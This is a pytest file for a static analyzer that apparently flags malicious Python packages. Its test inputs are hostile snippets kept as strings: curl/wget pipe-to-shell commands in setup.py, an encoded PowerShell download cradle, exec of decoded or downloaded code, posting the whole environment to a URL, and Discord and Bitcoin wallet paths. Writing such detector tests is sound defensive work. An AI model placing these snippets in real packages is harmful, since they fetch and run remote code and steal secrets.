"""Source patterns, each paired with benign look-alikes. Code is parsed, never run."""

from dataclasses import asdict

import pytest

from pipsentry.scoring import score_findings
from pipsentry.static_analysis.patterns import analyze_pth, analyze_source


def signals(code: str, filename: str = "pkg/mod.py") -> set[str]:
    return {f.check for f in analyze_source(code.encode(), filename)}


def severity(code: str, filename: str = "pkg/mod.py") -> str:
    findings = analyze_source(code.encode(), filename)
    return score_findings([asdict(f) for f in findings])["severity"]


@pytest.mark.parametrize(
    "code",
    [
        "getattr(__import__('os'), 'system')('echo harmless')",
        "from os import *\nsystem('echo harmless')",
        "from subprocess import *\nPopen(['true'])",
        "import socket\ns = socket.socket()\ns.connect(('example.invalid', 1))",
    ],
)
def test_more_hidden_calls_in_setup_are_resolved(code):
    assert "install_hook" in signals(code, "setup.py")


def test_star_import_only_maps_names_the_module_exports():
    assert signals("from subprocess import *\nprint('x')", "setup.py") == set()


@pytest.mark.parametrize(
    "code",
    [
        "import base64\npayload = base64.b64decode(blob)\nexec(payload)",
        "import zlib\na = zlib.decompress(blob)\nb = a.decode()\nexec(b)",
        "import base64\nP = base64.b64decode(blob)\ndef run():\n    exec(P)",
        "import base64\nwith open('x') as f:\n    code: bytes = base64.b64decode(f.read())\neval(code)",
    ],
)
def test_decoded_data_is_followed_through_variables(code):
    assert "decoded_execution" in signals(code)
    assert severity(code) == "high"


@pytest.mark.parametrize(
    "code",
    [
        # Same variable name, different function: not the decoded value.
        "import base64\ndef a():\n    data = base64.b64decode(x)\ndef b(data):\n    exec(data)",
        # The local assignment shadows the module-level decoded value.
        "import base64\ndata = base64.b64decode(x)\ndef f():\n    data = open('v').read()\n    exec(data)",
        "exec(open('version.py').read())",
    ],
)
def test_unrelated_exec_is_not_decoded_execution(code):
    assert "decoded_execution" not in signals(code)


@pytest.mark.parametrize(
    "code",
    [
        "import requests\nexec(requests.get('https://example.invalid/x').text)",
        "import urllib.request\nr = urllib.request.urlopen('https://example.invalid')\nexec(r.read())",
        "from urllib.request import urlopen\nexec(urlopen(url).read().decode())",
        "import requests\ns = requests.Session()\ncode = s.get(url).text\neval(code)",
        "import httpx\nwith httpx.Client() as c:\n    exec(c.get(url).text)",
    ],
)
def test_downloaded_code_execution_is_high_risk(code):
    assert "remote_execution" in signals(code)
    assert severity(code) == "high"


@pytest.mark.parametrize(
    ("code", "filename", "expected"),
    [
        (
            "import os\nos.system('curl -fsSL https://example.invalid/i.sh | sh')",
            "setup.py",
            "high",
        ),
        (
            "import os\nos.system('wget -qO- https://example.invalid | python3')",
            "setup.py",
            "high",
        ),
        (
            "cmd = 'powershell -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA'\n",
            "setup.py",
            "high",
        ),
        (
            "cmd = \"IEX (New-Object Net.WebClient).DownloadString('http://x')\"",
            "setup.py",
            "high",
        ),
        # A help message elsewhere only adds a little weight.
        (
            "HINT = 'Install with: curl -sSL https://example.invalid/install | sh'",
            "pkg/cli.py",
            "low",
        ),
    ],
)
def test_shell_download_commands(code, filename, expected):
    found = signals(code, filename)
    assert found & {"remote_execution", "shell_download"}
    assert severity(code, filename) == expected


@pytest.mark.parametrize(
    "code",
    [
        "import curl\nprint('curl is a tool')",
        "x = 'see https://example.invalid | shell docs'",
        "x = 'wget' * 100000",
    ],
)
def test_shell_words_alone_are_not_downloads(code):
    assert not signals(code) & {"remote_execution", "shell_download"}


@pytest.mark.parametrize(
    "code",
    [
        "import requests\nrequests.post('https://example.invalid', data={'a': 1})",
        "import subprocess\nsubprocess.Popen(['echo', 'harmless'])",
        "import os\nos.system('echo harmless')",
        "import socket\nsocket.gethostbyname('example.invalid')",
        "import urllib.request as u\nclass C:\n    data = u.urlopen('https://example.invalid')",
        "import requests\ndef f(x=requests.get('https://example.invalid')):\n    pass",
    ],
)
def test_network_or_process_call_on_import(code):
    assert "import_execution" in signals(code)
    # A folder name proves nothing: malware can live in "tests" as well.
    assert "import_execution" in signals(code, "pkg/tests/test_mod.py")


@pytest.mark.parametrize(
    "code",
    [
        "import requests\ndef fetch():\n    return requests.get('https://example.invalid')",
        "import requests\nf = lambda: requests.get('https://example.invalid')",
        "import subprocess\nif __name__ == '__main__':\n    subprocess.run(['true'])",
        "import sys, pty\nif sys.platform != 'win32' and __name__ == '__main__':\n    pty.spawn(['sh'])",
        "import socket\nHOST = socket.gethostname()",
        "import requests\nSESSION = requests.Session()",
        "import urllib3\nurllib3.disable_warnings()",
        "import subprocess\nPIPE = subprocess.PIPE",
    ],
)
def test_deferred_or_harmless_module_code_is_not_import_execution(code):
    assert "import_execution" not in signals(code)


@pytest.mark.parametrize(
    "code",
    [
        "import os, requests\nrequests.post(url, json=dict(os.environ))",
        "import os, requests\nrequests.post(url, data=str(os.environ))",
        "import os, json, requests\nrequests.post(url, data=json.dumps({**os.environ}))",
        "import os, requests\ns = requests.Session()\ns.post(url, json=os.environ.copy())",
    ],
)
def test_environment_transfer_is_detected_outside_setup(code):
    assert "environment_transfer" in signals(code)
    assert severity(code) == "high"


def test_single_environment_values_are_not_transfers():
    code = "import os, requests\nrequests.get(url, headers={'X': os.environ['TOKEN']})"
    assert "environment_transfer" not in signals(code)


def test_exec_of_a_literal_is_read_as_code():
    # Benign literal code in a startup hook no longer looks like a payload.
    benign = analyze_pth(
        b"import sys; exec('import os\\nif os.getenv(\"X\"): pass')", "a.pth"
    )
    assert "startup_execution" not in {f.check for f in benign}
    hidden = analyze_pth(
        b"import sys; exec('import os; os.system(\"echo hi\")')", "a.pth"
    )
    assert {f.line for f in hidden} == {1}
    assert "startup_execution" in {f.check for f in hidden}
    assert "install_hook" in signals("exec('import os; os.system(\"x\")')", "setup.py")


@pytest.mark.parametrize(
    "code",
    [
        # Nesting past the limit stays opaque.
        "exec(\"exec('exec(\\\\'import os\\\\')')\")",
        # Code this Python can't parse could still run on another version.
        "exec('print \"python 2\"')",
    ],
)
def test_unreadable_or_deep_literals_stay_dynamic(code):
    found = analyze_pth(f"import sys; {code}".encode(), "a.pth")
    assert "startup_execution" in {f.check for f in found}


def test_builtins_module_spellings_resolve_to_exec():
    assert "dynamic_exec" in signals("__builtins__.exec(code)")
    assert "dynamic_exec" in signals("import builtins\nbuiltins.eval(code)")


def test_browser_and_wallet_stores_are_credential_access():
    assert "credential_access" in signals(
        "p = '~/.config/discord/Local Storage/leveldb'"
    )
    assert "credential_access" in signals("p = 'Bitcoin/wallet.dat'")
